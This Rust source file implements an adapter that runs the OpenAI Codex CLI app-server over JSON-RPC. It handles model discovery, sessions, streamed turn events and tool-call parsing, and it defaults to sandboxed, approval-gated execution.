// SPDX-License-Identifier: AGPL-3.0-only

//! OpenAI Codex CLI App Server adapter (`codex app-server` over STDIO JSON-RPC).
//!
//! Invokes the official `codex` binary directly without shell interpolation,
//! preserving official OpenAI authentication and never reading OAuth tokens or
//! modifying `~/.codex/config.toml`.

use std::sync::Arc;
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use kat0_nex0_core::config::{AgentConfig, PayloadLimits};
use kat0_nex0_core::error::CoreError;
use kat0_nex0_core::mcp::McpServerInjection;
use kat0_nex0_core::permissions::{
    CanonicalWorkspaceRoot, NativeSandboxPolicy, OperationKind, PermissionDecision,
    has_shell_metacharacters,
};
use kat0_nex0_core::redaction::WireTracer;
use kat0_nex0_core::runtime::{
    BoxFuture, ConfirmedSessionConfig, ModeOption, ModelDescriptor, NativeSessionHandle, PlanStep,
    PlanStepPriority, PromptInput, ReasoningOption, RuntimeAdapter, RuntimeCapabilities,
    RuntimeCatalog, RuntimeHostMediator, SessionConfigRequest, ToolCallEventKind,
    ToolCallEventStatus, ToolDiff, ToolLocation, TurnEvent, TurnEventSink, TurnOutcome,
    classify_runtime_error,
};
use kat0_nex0_core::session::{RuntimeId, SessionId, TaskStatus, TurnState};
use secrecy::ExposeSecret;
use serde_json::{Value, json};
use tokio::sync::Mutex;

use crate::jsonrpc::{
    ChildJsonRpcClient, ChildStdinHandle, ERR_METHOD_NOT_FOUND, JsonRpcError, TurnTimeouts,
    is_runtime_timeout_error,
};
use crate::probe_runtime_with_timeout;
use crate::supervisor::DEFAULT_SHUTDOWN_GRACE;

const CODEX_RPC_TIMEOUT: Duration = Duration::from_secs(15);
const CODEX_MODES_TIMEOUT: Duration = Duration::from_secs(5);
const DEFAULT_CODEX_TURN_IDLE_TIMEOUT: Duration = Duration::from_secs(120);
const DEFAULT_CODEX_TURN_MAX_TIMEOUT: Duration = Duration::from_secs(1_800);

/// Adapter for `codex app-server` implementing [`RuntimeAdapter`].
#[derive(Debug)]
pub(crate) struct CodexAppServerAdapter {
    runtime_id: RuntimeId,
    config: AgentConfig,
    limits: PayloadLimits,
    tracer: WireTracer,
    turn_timeouts: TurnTimeouts,
    blocked_env_vars: Vec<String>,
    client: Arc<Mutex<Option<ChildJsonRpcClient>>>,
    injected_mcp_key: Arc<Mutex<Option<String>>>,
    cancel_stdin: Arc<Mutex<Option<ChildStdinHandle>>>,
    active_turn_id: Arc<Mutex<Option<String>>>,
}

impl CodexAppServerAdapter {
    /// Creates a new Codex App Server adapter bound to `config`.
    #[must_use]
    pub fn new(
        runtime_id: RuntimeId,
        config: AgentConfig,
        limits: PayloadLimits,
        tracer: WireTracer,
    ) -> Self {
        Self {
            runtime_id,
            config,
            limits,
            tracer,
            turn_timeouts: TurnTimeouts::new(
                DEFAULT_CODEX_TURN_IDLE_TIMEOUT,
                DEFAULT_CODEX_TURN_MAX_TIMEOUT,
            ),
            blocked_env_vars: Vec::new(),
            client: Arc::new(Mutex::new(None)),
            injected_mcp_key: Arc::new(Mutex::new(None)),
            cancel_stdin: Arc::new(Mutex::new(None)),
            active_turn_id: Arc::new(Mutex::new(None)),
        }
    }

    /// Overrides the per-turn activity-aware timeout budget.
    #[must_use]
    pub const fn with_turn_timeouts(mut self, timeouts: TurnTimeouts) -> Self {
        self.turn_timeouts = timeouts;
        self
    }

    /// Configures environment variable names stripped from the child process environment.
    #[must_use]
    pub fn with_blocked_env_vars(mut self, vars: Vec<String>) -> Self {
        self.blocked_env_vars = vars;
        self
    }

    async fn ensure_initialized<'a>(
        &'a self,
        guard: &'a mut Option<ChildJsonRpcClient>,
        mcp_servers: &[McpServerInjection],
        sandbox: Option<&NativeSandboxPolicy>,
    ) -> Result<&'a mut ChildJsonRpcClient, CoreError> {
        let desired_key = codex_launch_fingerprint(mcp_servers, sandbox);
        let should_respawn = if guard.is_some() {
            let current_key = self.injected_mcp_key.lock().await;
            (!mcp_servers.is_empty() || sandbox.is_some())
                && current_key.as_deref() != Some(desired_key.as_str())
        } else {
            false
        };

        if should_respawn && let Some(mut old) = guard.take() {
            let _ = old.shutdown(DEFAULT_SHUTDOWN_GRACE).await;
        }

        if guard.is_none() {
            let (mut args, extra_env) = build_codex_ephemeral_args(mcp_servers, sandbox);
            args.extend(self.config.args.iter().cloned());

            let mut spawned = ChildJsonRpcClient::spawn_with_env(
                "codex",
                &self.config.command,
                &args,
                &extra_env,
                &self.blocked_env_vars,
                self.limits,
                self.tracer.clone(),
            )?;
            let init_params = json!({
                "clientInfo": {
                    "name": "kat0-nex0",
                    "version": env!("CARGO_PKG_VERSION"),
                },
                "capabilities": {
                    "experimentalApi": true,
                },
            });
            if let Err(err) = spawned
                .send_request("initialize", init_params, CODEX_RPC_TIMEOUT, |_, _| {})
                .await
            {
                let msg = err.to_string().to_ascii_lowercase();
                if msg.contains("-32602") || msg.contains("invalid params") {
                    let legacy_init = json!({
                        "clientInfo": {
                            "name": "kat0-nex0",
                            "version": env!("CARGO_PKG_VERSION"),
                        }
                    });
                    let _ = spawned
                        .send_request("initialize", legacy_init, CODEX_RPC_TIMEOUT, |_, _| {})
                        .await?;
                } else {
                    return Err(err);
                }
            }
            let _ = spawned.send_notification("initialized", json!({})).await;
            let cancel_handle = spawned.stdin_handle();
            {
                let mut writer_slot = self.cancel_stdin.lock().await;
                *writer_slot = Some(cancel_handle);
            }
            {
                let mut key_slot = self.injected_mcp_key.lock().await;
                *key_slot = Some(desired_key);
            }
            *guard = Some(spawned);
        }
        guard
            .as_mut()
            .ok_or_else(|| CoreError::Runtime("codex client failed to initialize".to_owned()))
    }
}

impl RuntimeAdapter for CodexAppServerAdapter {
    fn runtime_id(&self) -> &RuntimeId {
        &self.runtime_id
    }

    fn binary_version(&self) -> BoxFuture<'_, Result<String, CoreError>> {
        Box::pin(async move {
            let report = probe_runtime_with_timeout(
                self.runtime_id.as_str().to_owned(),
                self.config.clone(),
                self.blocked_env_vars.clone(),
                Duration::from_secs(5),
                DEFAULT_SHUTDOWN_GRACE,
            )
            .await;
            if !report.available {
                return Err(CoreError::Runtime(format!(
                    "runtime '{}' unavailable: {}",
                    self.runtime_id,
                    report.detail.unwrap_or_else(|| "unknown error".to_owned())
                )));
            }
            Ok(report.version.unwrap_or_else(|| "unknown".to_owned()))
        })
    }

    fn discover_models(&self) -> BoxFuture<'_, Result<RuntimeCatalog, CoreError>> {
        Box::pin(async move {
            let version = self.binary_version().await?;
            let mut guard = self.client.lock().await;
            let client = self.ensure_initialized(&mut guard, &[], None).await?;
            let result = client
                .send_request("model/list", json!({}), CODEX_RPC_TIMEOUT, |_, _| {})
                .await?;

            let models = parse_codex_models(&self.runtime_id, &result);
            let has_reasoning = models.iter().any(|m| !m.reasoning_options.is_empty());

            let (modes, default_mode) = match client
                .send_request(
                    "collaborationMode/list",
                    json!({}),
                    CODEX_MODES_TIMEOUT,
                    |_, _| {},
                )
                .await
            {
                Ok(raw_modes) => parse_codex_collaboration_modes(&raw_modes),
                Err(err) => {
                    tracing::debug!(
                        "codex collaborationMode/list unavailable (degrading to no modes): {err}"
                    );
                    if is_runtime_timeout_error(&err) {
                        {
                            let mut writer_slot = self.cancel_stdin.lock().await;
                            *writer_slot = None;
                        }
                        if let Some(mut stale) = guard.take() {
                            let _ = stale.shutdown(DEFAULT_SHUTDOWN_GRACE).await;
                        }
                    }
                    (Vec::new(), None)
                }
            };

            Ok(RuntimeCatalog {
                runtime_id: self.runtime_id.clone(),
                binary_version: version,
                capabilities: RuntimeCapabilities {
                    load_session: true,
                    resume_session: true,
                    reasoning_options: has_reasoning,
                    mcp_injection: true,
                },
                models,
                modes,
                default_mode,
                discovered_at_ms: now_epoch_ms(),
            })
        })
    }

    fn start_session(
        &self,
        _logical_session_id: &SessionId,
        cwd: &CanonicalWorkspaceRoot,
        model_id: &str,
        reasoning_effort: Option<&str>,
        mcp_servers: &[McpServerInjection],
        sandbox: &NativeSandboxPolicy,
    ) -> BoxFuture<'_, Result<NativeSessionHandle, CoreError>> {
        let cwd_str = cwd.as_str().to_owned();
        let model = model_id.to_owned();
        let effort = reasoning_effort.map(str::to_owned);
        let injected = mcp_servers.to_vec();
        let sandbox = sandbox.clone();
        Box::pin(async move {
            let mut guard = self.client.lock().await;
            let client = self
                .ensure_initialized(&mut guard, &injected, Some(&sandbox))
                .await?;

            let sandbox_mode = effective_codex_sandbox_mode(&sandbox);
            let mut params = json!({
                "cwd": cwd_str,
                "model": model,
                "sandbox": sandbox_mode,
                "approvalPolicy": map_codex_approval_policy(&sandbox),
            });
            if let Some(eff) = effort
                && let Some(obj) = params.as_object_mut()
            {
                obj.insert("reasoningEffort".to_owned(), Value::String(eff));
            }

            let result = client
                .send_request("thread/start", params, CODEX_RPC_TIMEOUT, |_, _| {})
                .await?;

            let native_id = extract_string_field(&result, &["threadId", "id"])
                .or_else(|| {
                    result
                        .get("thread")
                        .and_then(|t| extract_string_field(t, &["id", "threadId"]))
                })
                .ok_or_else(|| {
                    CoreError::Runtime("codex thread/start response missing thread id".to_owned())
                })?;

            Ok(NativeSessionHandle {
                runtime_id: self.runtime_id.clone(),
                native_session_id: native_id,
            })
        })
    }

    fn configure_session(
        &self,
        _native_session: &NativeSessionHandle,
        config: SessionConfigRequest<'_>,
    ) -> BoxFuture<'_, Result<ConfirmedSessionConfig, CoreError>> {
        // Codex app-server applies `model`, `effort`, and `collaborationMode` per
        // `turn/start` request, so updating configuration on an open thread needs no RPC.
        let model_id = config.model_id.to_owned();
        let reasoning_effort = config.reasoning_effort.map(str::to_owned);
        let confirmed_mode_id = config.mode_id.map(str::to_owned);
        Box::pin(async move {
            Ok(ConfirmedSessionConfig {
                model_id,
                reasoning_effort,
                confirmed_mode_id,
                verified_by_runtime: false,
            })
        })
    }

    fn run_turn(
        &self,
        input: PromptInput,
        mut sink: TurnEventSink,
    ) -> BoxFuture<'_, Result<TurnOutcome, CoreError>> {
        Box::pin(async move {
            let mut guard = self.client.lock().await;
            let client = self.ensure_initialized(&mut guard, &[], None).await?;

            let effective_prompt = input.effective_prompt();
            let mut input_items =
                Vec::with_capacity(input.images.len() + input.embedded_resources.len() + 1);
            if !effective_prompt.is_empty()
                || (input.images.is_empty() && input.embedded_resources.is_empty())
            {
                input_items.push(json!({
                    "type": "text",
                    "text": effective_prompt,
                }));
            }
            for resource in &input.embedded_resources {
                input_items.push(json!({
                    "type": "text",
                    "text": resource.format_untrusted_block(),
                }));
            }
            for img in &input.images {
                input_items.push(json!({
                    "type": "image",
                    "url": img.to_data_url(),
                }));
            }
            let params = build_codex_turn_start_params(
                &input.native_session.native_session_id,
                &input.model_id,
                input.reasoning_effort.as_deref(),
                input.mode_id.as_deref(),
                input_items,
            );

            let session_id = input.session_id.clone();
            let workspace_root = input.workspace_root.clone();
            let runtime_id = self.runtime_id.clone();
            let mediator = input.host_mediator.clone();

            let mut accumulated = String::new();
            let mut streamed_completion: Option<(TurnState, Option<u64>, Option<u64>)> = None;

            let start_result = match client
                .send_request_with_handler(
                    "turn/start",
                    params,
                    TurnTimeouts::fixed(CODEX_RPC_TIMEOUT),
                    |method, notif| {
                        handle_codex_notification(
                            method,
                            notif,
                            &mut accumulated,
                            &mut streamed_completion,
                            sink.as_mut(),
                        );
                    },
                    {
                        let session_id = session_id.clone();
                        let workspace_root = workspace_root.clone();
                        let runtime_id = runtime_id.clone();
                        let mediator = mediator.clone();
                        move |req_method, req_params| {
                            handle_codex_server_request(
                                session_id.clone(),
                                workspace_root.clone(),
                                runtime_id.clone(),
                                mediator.clone(),
                                req_method,
                                req_params,
                            )
                        }
                    },
                )
                .await
            {
                Ok(res) => res,
                Err(err) => {
                    if is_runtime_timeout_error(&err) {
                        {
                            let mut writer_slot = self.cancel_stdin.lock().await;
                            *writer_slot = None;
                        }
                        if let Some(mut stale) = guard.take() {
                            let _ = stale.shutdown(DEFAULT_SHUTDOWN_GRACE).await;
                        }
                    }
                    return Err(classify_codex_session_error(err));
                }
            };

            let turn_id = extract_string_field(&start_result, &["turnId", "id"]).or_else(|| {
                start_result
                    .get("turn")
                    .and_then(|t| extract_string_field(t, &["id", "turnId"]))
            });
            {
                let mut active = self.active_turn_id.lock().await;
                *active = turn_id;
            }

            let confirmed_model_id = extract_codex_model(&start_result)
                .or_else(|| (!input.model_id.is_empty()).then_some(input.model_id.clone()));

            // If turn/start returned final text synchronously, avoid waiting for a second completion event.
            if let Some(direct_text) = extract_string_field(&start_result, &["text", "output"])
                && !direct_text.is_empty()
            {
                if accumulated.is_empty() {
                    sink(TurnEvent::TextDelta(direct_text.clone()));
                    accumulated.push_str(&direct_text);
                }
                let (real_in, real_out) = extract_usage(&start_result);
                let mut active = self.active_turn_id.lock().await;
                *active = None;
                return Ok(TurnOutcome {
                    state: TurnState::Completed,
                    final_text: accumulated,
                    real_input_tokens: real_in,
                    real_output_tokens: real_out,
                    confirmed_model_id,
                });
            }

            let (state, real_in, real_out) = if let Some(done) = streamed_completion {
                done
            } else {
                let wait_res = client
                    .read_notifications_until_with_handler(
                        self.turn_timeouts,
                        |method, notif| {
                            let mut done = None;
                            handle_codex_notification(
                                method,
                                notif,
                                &mut accumulated,
                                &mut done,
                                sink.as_mut(),
                            );
                            done
                        },
                        move |req_method, req_params| {
                            handle_codex_server_request(
                                session_id.clone(),
                                workspace_root.clone(),
                                runtime_id.clone(),
                                mediator.clone(),
                                req_method,
                                req_params,
                            )
                        },
                    )
                    .await;
                match wait_res {
                    Ok(done) => done,
                    Err(err) => {
                        {
                            let mut active = self.active_turn_id.lock().await;
                            *active = None;
                        }
                        if is_runtime_timeout_error(&err) {
                            {
                                let mut writer_slot = self.cancel_stdin.lock().await;
                                *writer_slot = None;
                            }
                            if let Some(mut stale) = guard.take() {
                                let _ = stale.shutdown(DEFAULT_SHUTDOWN_GRACE).await;
                            }
                        }
                        return Err(classify_codex_session_error(err));
                    }
                }
            };

            {
                let mut active = self.active_turn_id.lock().await;
                *active = None;
            }

            Ok(TurnOutcome {
                state,
                final_text: accumulated,
                real_input_tokens: real_in,
                real_output_tokens: real_out,
                confirmed_model_id,
            })
        })
    }

    fn cancel_turn(
        &self,
        native_session: &NativeSessionHandle,
    ) -> BoxFuture<'_, Result<(), CoreError>> {
        let thread_id = native_session.native_session_id.clone();
        Box::pin(async move {
            let turn_id = self.active_turn_id.lock().await.clone();
            let writer = self.cancel_stdin.lock().await.clone();
            if let Some(stdin) = writer {
                let mut params = json!({ "threadId": thread_id });
                if let Some(tid) = turn_id
                    && let Some(obj) = params.as_object_mut()
                {
                    obj.insert("turnId".to_owned(), Value::String(tid));
                }
                if let Err(err) = stdin.send_notification("turn/cancel", params).await {
                    tracing::warn!("failed sending codex turn/cancel notification: {err}");
                    return Err(err);
                }
            }
            Ok(())
        })
    }

    fn shutdown(&self) -> BoxFuture<'_, Result<(), CoreError>> {
        Box::pin(async move {
            {
                let mut writer_slot = self.cancel_stdin.lock().await;
                *writer_slot = None;
            }
            let mut guard = self.client.lock().await;
            if let Some(mut client) = guard.take() {
                let _ = client.shutdown(DEFAULT_SHUTDOWN_GRACE).await;
            }
            Ok(())
        })
    }
}

fn handle_codex_notification(
    method: &str,
    params: &Value,
    accumulated: &mut String,
    completion: &mut Option<(TurnState, Option<u64>, Option<u64>)>,
    sink: &mut dyn FnMut(TurnEvent),
) {
    match method {
        "item/agentMessage/delta" | "turn/delta" | "agent_message_delta" => {
            if let Some(delta) = extract_string_field(params, &["delta", "text", "content"])
                && !delta.is_empty()
            {
                accumulated.push_str(&delta);
                sink(TurnEvent::TextDelta(delta));
            }
        }
        "item/reasoning/delta"
        | "item/reasoning/summaryTextDelta"
        | "item/reasoning/textDelta"
        | "reasoning/delta" => {
            if let Some(delta) = extract_string_field(params, &["delta", "text", "summary"])
                && !delta.is_empty()
            {
                sink(TurnEvent::ThoughtDelta(delta));
            }
        }
        "item/commandExecution/outputDelta"
        | "commandExecution/outputDelta"
        | "item/command/outputDelta" => {
            if let Some(delta) = extract_string_field(params, &["delta", "output", "text"])
                && !delta.is_empty()
            {
                let call_id = extract_string_field(params, &["itemId", "callId", "id"])
                    .unwrap_or_else(|| "codex-commandExecution".to_owned());
                let terminal_id = format!("term-{call_id}");
                sink(TurnEvent::TerminalOutputDelta {
                    call_id,
                    terminal_id,
                    chunk: delta,
                });
            }
        }
        "item/started" => {
            if let Some(ev) = parse_codex_tool_started(params) {
                sink(ev);
            }
        }
        "item/completed" => {
            if let Some(exit_ev) = parse_codex_terminal_exited(params) {
                sink(exit_ev);
            }
            if let Some(ev) = parse_codex_tool_completed(params) {
                sink(ev);
            }
        }
        "turn/plan/updated" => {
            if let Some(steps) = parse_codex_plan_steps(params) {
                sink(TurnEvent::PlanUpdated(steps));
            }
        }
        "turn/completed" => {
            let status = extract_string_field(params, &["status"])
                .or_else(|| {
                    params
                        .get("turn")
                        .and_then(|t| extract_string_field(t, &["status"]))
                })
                .unwrap_or_else(|| "completed".to_owned());
            let state = match status.to_ascii_lowercase().as_str() {
                "completed" | "success" | "ok" => TurnState::Completed,
                "cancelled" | "canceled" | "interrupted" => TurnState::Cancelled,
                "failed" | "error" => TurnState::Failed,
                _ => TurnState::Uncertain,
            };
            let (real_in, real_out) = extract_usage(params);
            *completion = Some((state, real_in, real_out));
        }
        "turn/cancelled" => {
            *completion = Some((TurnState::Cancelled, None, None));
        }
        "turn/failed" => {
            *completion = Some((TurnState::Failed, None, None));
        }
        _ => {}
    }
}

fn parse_codex_tool_started(params: &Value) -> Option<TurnEvent> {
    let item = params.get("item").unwrap_or(params);
    let item_type = extract_string_field(item, &["type"])?;
    let (kind, title) = match item_type.as_str() {
        "commandExecution" => {
            let cmd = extract_string_field(item, &["command"]).unwrap_or_else(|| "command".into());
            (ToolCallEventKind::Execute, format!("Execute: {cmd}"))
        }
        "fileChange" => {
            let path = extract_string_field(item, &["path"])
                .or_else(|| {
                    item.get("changes")
                        .and_then(Value::as_array)
                        .and_then(|arr| arr.first())
                        .and_then(|c| extract_string_field(c, &["path"]))
                })
                .unwrap_or_else(|| "files".into());
            (ToolCallEventKind::Edit, format!("Edit: {path}"))
        }
        "mcpToolCall" => {
            let tool =
                extract_string_field(item, &["tool", "name"]).unwrap_or_else(|| "mcp_tool".into());
            let server = extract_string_field(item, &["server"]);
            let title = match server {
                Some(srv) => format!("MCP {srv}/{tool}"),
                None => format!("MCP {tool}"),
            };
            (ToolCallEventKind::Other, title)
        }
        "webSearch" => {
            let query = extract_string_field(item, &["query"]).unwrap_or_else(|| "web".into());
            (ToolCallEventKind::Fetch, format!("Search: {query}"))
        }
        _ => return None,
    };
    let (locations, diff) = if item_type == "fileChange" {
        extract_codex_file_change_details(item)
    } else {
        (Vec::new(), None)
    };
    let call_id = extract_string_field(item, &["id", "callId"])
        .unwrap_or_else(|| format!("codex-{item_type}"));
    Some(TurnEvent::ToolCallStarted {
        call_id,
        title,
        kind,
        status: ToolCallEventStatus::InProgress,
        locations,
        diff,
    })
}

fn parse_codex_terminal_exited(params: &Value) -> Option<TurnEvent> {
    let item = params.get("item").unwrap_or(params);
    let item_type = extract_string_field(item, &["type"])?;
    if item_type != "commandExecution" {
        return None;
    }
    let call_id = extract_string_field(item, &["id", "callId"])
        .unwrap_or_else(|| "codex-commandExecution".to_owned());
    let exit_code = item
        .get("exitCode")
        .and_then(Value::as_i64)
        .and_then(|code| i32::try_from(code).ok());
    Some(TurnEvent::TerminalExited {
        terminal_id: format!("term-{call_id}"),
        call_id,
        exit_code,
        truncated: false,
    })
}

fn parse_codex_tool_completed(params: &Value) -> Option<TurnEvent> {
    let item = params.get("item").unwrap_or(params);
    let item_type = extract_string_field(item, &["type"])?;
    if !matches!(
        item_type.as_str(),
        "commandExecution" | "fileChange" | "mcpToolCall" | "webSearch"
    ) {
        return None;
    }
    let call_id = extract_string_field(item, &["id", "callId"])
        .unwrap_or_else(|| format!("codex-{item_type}"));
    let exit_failed = item
        .get("exitCode")
        .and_then(Value::as_i64)
        .is_some_and(|code| code != 0);
    let status_failed = extract_string_field(item, &["status"]).is_some_and(|s| {
        matches!(
            s.to_ascii_lowercase().as_str(),
            "failed" | "error" | "declined"
        )
    });
    let status = if exit_failed || status_failed {
        ToolCallEventStatus::Failed
    } else {
        ToolCallEventStatus::Completed
    };
    let output = extract_string_field(item, &["aggregatedOutput", "output", "error"]);
    let (locations, diff) = if item_type == "fileChange" {
        extract_codex_file_change_details(item)
    } else {
        (Vec::new(), None)
    };
    Some(TurnEvent::ToolCallUpdated {
        call_id,
        title: None,
        kind: None,
        status: Some(status),
        output,
        locations,
        diff,
    })
}

fn extract_codex_file_change_details(item: &Value) -> (Vec<ToolLocation>, Option<ToolDiff>) {
    let mut locations = Vec::new();
    let mut diff = None;

    if let Some(changes) = item.get("changes").and_then(Value::as_array) {
        for change in changes {
            let Some(path) = extract_string_field(change, &["path", "filePath"]) else {
                continue;
            };
            let line = change
                .get("line")
                .or_else(|| change.get("startLine"))
                .and_then(Value::as_u64)
                .and_then(|v| u32::try_from(v).ok());
            locations.push(ToolLocation {
                path: path.clone(),
                line,
            });
            if diff.is_none()
                && let Some(new_text) = extract_string_field(
                    change,
                    &["newText", "after", "updatedContent", "content", "diff"],
                )
            {
                let old_text =
                    extract_string_field(change, &["oldText", "before", "originalContent"]);
                diff = Some(ToolDiff {
                    path,
                    old_text,
                    new_text,
                });
            }
        }
    }

    if locations.is_empty()
        && let Some(path) = extract_string_field(item, &["path", "filePath"])
    {
        let line = item
            .get("line")
            .or_else(|| item.get("startLine"))
            .and_then(Value::as_u64)
            .and_then(|v| u32::try_from(v).ok());
        locations.push(ToolLocation {
            path: path.clone(),
            line,
        });
        if diff.is_none()
            && let Some(new_text) = extract_string_field(
                item,
                &["newText", "after", "updatedContent", "content", "diff"],
            )
        {
            let old_text = extract_string_field(item, &["oldText", "before", "originalContent"]);
            diff = Some(ToolDiff {
                path,
                old_text,
                new_text,
            });
        }
    }

    (locations, diff)
}

fn parse_codex_plan_steps(params: &Value) -> Option<Vec<PlanStep>> {
    let entries = params.get("plan").and_then(Value::as_array)?;
    let mut steps = Vec::with_capacity(entries.len());
    for entry in entries {
        let Some(content) = extract_string_field(entry, &["step", "content", "title"]) else {
            continue;
        };
        let status_raw = extract_string_field(entry, &["status"]).unwrap_or_default();
        let status = match status_raw.to_ascii_lowercase().as_str() {
            "completed" | "done" => TaskStatus::Completed,
            "in_progress" | "inprogress" => TaskStatus::InProgress,
            "blocked" | "failed" => TaskStatus::Blocked,
            _ => TaskStatus::Pending,
        };
        steps.push(PlanStep {
            content,
            priority: PlanStepPriority::Medium,
            status,
        });
    }
    Some(steps)
}

fn build_codex_turn_start_params(
    thread_id: &str,
    model_id: &str,
    reasoning_effort: Option<&str>,
    mode_id: Option<&str>,
    input_items: Vec<Value>,
) -> Value {
    let mut params = json!({
        "threadId": thread_id,
        "model": model_id,
        "input": input_items,
    });
    if let Some(obj) = params.as_object_mut() {
        if let Some(effort) = reasoning_effort.filter(|e| !e.trim().is_empty()) {
            obj.insert("effort".to_owned(), Value::String(effort.to_owned()));
        }
        // Per official `codex app-server 0.175.0` `TurnStartParams.json`:
        // `collaborationMode` takes precedence over top-level `model`, `effort`,
        // and `developer_instructions`. Always carry the active `model_id` and
        // `reasoning_effort` inside `settings` with `developer_instructions: null`
        // (use built-in instructions for the selected mode), leaving `approvalPolicy`
        // and `sandboxPolicy` strictly governed by `WorkspacePermissionManager`.
        if let Some(mode) = mode_id.filter(|m| !m.trim().is_empty())
            && !model_id.trim().is_empty()
        {
            let effort_val = reasoning_effort
                .filter(|e| !e.trim().is_empty())
                .map_or(Value::Null, |e| Value::String(e.to_owned()));
            obj.insert(
                "collaborationMode".to_owned(),
                json!({
                    "mode": mode,
                    "settings": {
                        "model": model_id,
                        "reasoning_effort": effort_val,
                        "developer_instructions": Value::Null,
                    }
                }),
            );
        }
    }
    params
}

fn parse_codex_collaboration_modes(result: &Value) -> (Vec<ModeOption>, Option<String>) {
    let entries = result
        .get("data")
        .and_then(Value::as_array)
        .or_else(|| result.get("modes").and_then(Value::as_array))
        .or_else(|| result.as_array());

    let Some(entries) = entries else {
        return (Vec::new(), None);
    };

    let mut modes: Vec<ModeOption> = Vec::with_capacity(entries.len());
    for item in entries {
        let Some(id) = extract_string_field(item, &["mode", "id"]) else {
            continue;
        };
        if modes.iter().any(|existing| existing.id == id) {
            continue;
        }
        let label =
            extract_string_field(item, &["name", "label"]).unwrap_or_else(|| capitalize_label(&id));
        let description = extract_string_field(item, &["description"]);
        modes.push(ModeOption {
            id,
            label,
            description,
        });
    }

    if modes.is_empty() {
        return (modes, None);
    }

    // `codex app-server 0.175.0` returns `["plan", "default"]`; prefer `"default"`
    // explicitly when present so new sessions never start in Plan mode by accident.
    let default_mode = modes
        .iter()
        .find(|m| m.id == "default")
        .or_else(|| modes.first())
        .map(|m| m.id.clone());

    (modes, default_mode)
}

fn parse_codex_models(runtime_id: &RuntimeId, result: &Value) -> Vec<ModelDescriptor> {
    let entries = result
        .get("data")
        .and_then(Value::as_array)
        .or_else(|| result.get("models").and_then(Value::as_array))
        .or_else(|| result.as_array());

    let Some(entries) = entries else {
        return Vec::new();
    };

    let mut out = Vec::with_capacity(entries.len());
    for item in entries {
        let Some(model_id) = extract_string_field(item, &["id", "model"]) else {
            continue;
        };
        let display_name = extract_string_field(item, &["displayName", "name"])
            .unwrap_or_else(|| model_id.clone());
        let reasoning_options = parse_reasoning_options(item);
        let default_reasoning =
            extract_string_field(item, &["defaultReasoningEffort", "defaultEffort"])
                .or_else(|| reasoning_options.first().map(|opt| opt.id.clone()));
        let context_window_tokens = extract_context_window(item);

        out.push(ModelDescriptor {
            runtime_id: runtime_id.clone(),
            provider: "OpenAI".to_owned(),
            model_id,
            display_name,
            reasoning_options,
            default_reasoning,
            context_window_tokens,
        });
    }
    out
}

fn parse_reasoning_options(item: &Value) -> Vec<ReasoningOption> {
    let list = item
        .get("supportedReasoningEfforts")
        .and_then(Value::as_array)
        .or_else(|| item.get("reasoningEfforts").and_then(Value::as_array));

    let Some(list) = list else {
        return Vec::new();
    };

    let mut out = Vec::with_capacity(list.len());
    for entry in list {
        if let Some(raw) = entry.as_str() {
            out.push(ReasoningOption {
                id: raw.to_owned(),
                label: capitalize_label(raw),
                description: None,
            });
        } else if let Some(id) = extract_string_field(entry, &["reasoningEffort", "effort", "id"]) {
            let label = extract_string_field(entry, &["label", "name"])
                .unwrap_or_else(|| capitalize_label(&id));
            let description = extract_string_field(entry, &["description"]);
            out.push(ReasoningOption {
                id,
                label,
                description,
            });
        }
    }
    out
}

fn capitalize_label(raw: &str) -> String {
    let mut chars = raw.chars();
    match chars.next() {
        None => String::new(),
        Some(first) => format!("{}{}", first.to_uppercase(), chars.as_str()),
    }
}

fn extract_string_field(value: &Value, keys: &[&str]) -> Option<String> {
    for key in keys {
        if let Some(found) = value.get(*key).and_then(Value::as_str) {
            return Some(found.to_owned());
        }
    }
    None
}

fn extract_codex_model(value: &Value) -> Option<String> {
    extract_string_field(value, &["model"]).or_else(|| {
        value
            .get("turn")
            .and_then(|t| extract_string_field(t, &["model"]))
    })
}

fn extract_usage(value: &Value) -> (Option<u64>, Option<u64>) {
    let usage = value.get("usage").unwrap_or(value);
    let input = usage
        .get("inputTokens")
        .or_else(|| usage.get("input_tokens"))
        .and_then(Value::as_u64);
    let output = usage
        .get("outputTokens")
        .or_else(|| usage.get("output_tokens"))
        .and_then(Value::as_u64);
    (input, output)
}

fn extract_context_window(item: &Value) -> Option<u64> {
    for key in [
        "contextWindow",
        "context_window",
        "maxContextTokens",
        "max_context_tokens",
        "inputTokenLimit",
        "contextLength",
    ] {
        if let Some(val) = item.get(key).and_then(Value::as_u64)
            && val > 0
        {
            return Some(val);
        }
    }
    None
}

fn classify_codex_session_error(err: CoreError) -> CoreError {
    if let CoreError::Runtime(msg) = err {
        let classified = classify_runtime_error("codex", msg);
        if !matches!(classified, CoreError::Runtime(_)) {
            return classified;
        }
        if let CoreError::Runtime(ref raw) = classified {
            let lower = raw.to_ascii_lowercase();
            if lower.contains("thread not found")
                || lower.contains("unknown thread")
                || lower.contains("session not found")
                || (lower.contains("expired") && !lower.contains("token"))
            {
                return CoreError::NativeSessionLost(raw.clone());
            }
        }
        return classified;
    }
    err
}

fn now_epoch_ms() -> i64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .ok()
        .and_then(|d| i64::try_from(d.as_millis()).ok())
        .unwrap_or(0)
}

fn sanitize_codex_key(name: &str) -> String {
    name.chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || c == '_' || c == '-' {
                c
            } else {
                '_'
            }
        })
        .collect()
}

fn effective_codex_sandbox_mode(sandbox: &NativeSandboxPolicy) -> &str {
    if !sandbox.workspace_trusted {
        // Untrusted workspaces downgrade to read-only containment until explicit trust is granted.
        "read-only"
    } else {
        sandbox.profile.as_str()
    }
}

fn map_codex_approval_policy(_sandbox: &NativeSandboxPolicy) -> &'static str {
    // Codex CLI 0.175+ supports "on-request" and "never" ("untrusted" was removed).
    // Never emit "never": keep Codex's native escalation gate active.
    "on-request"
}

fn codex_launch_fingerprint(
    mcp_servers: &[McpServerInjection],
    sandbox: Option<&NativeSandboxPolicy>,
) -> String {
    let mut parts = Vec::with_capacity(mcp_servers.len() + 1);
    if let Some(sb) = sandbox {
        parts.push(format!(
            "sandbox:{}:{}:{}",
            sb.profile, sb.approval_policy, sb.workspace_trusted
        ));
    }
    for inj in mcp_servers {
        match inj {
            McpServerInjection::LoopbackHttp { name, url, .. } => {
                parts.push(format!("http:{name}:{url}"));
            }
            McpServerInjection::Stdio {
                name,
                command,
                args,
                ..
            } => {
                parts.push(format!("stdio:{name}:{command}:{}", args.join(",")));
            }
        }
    }
    parts.join("|")
}
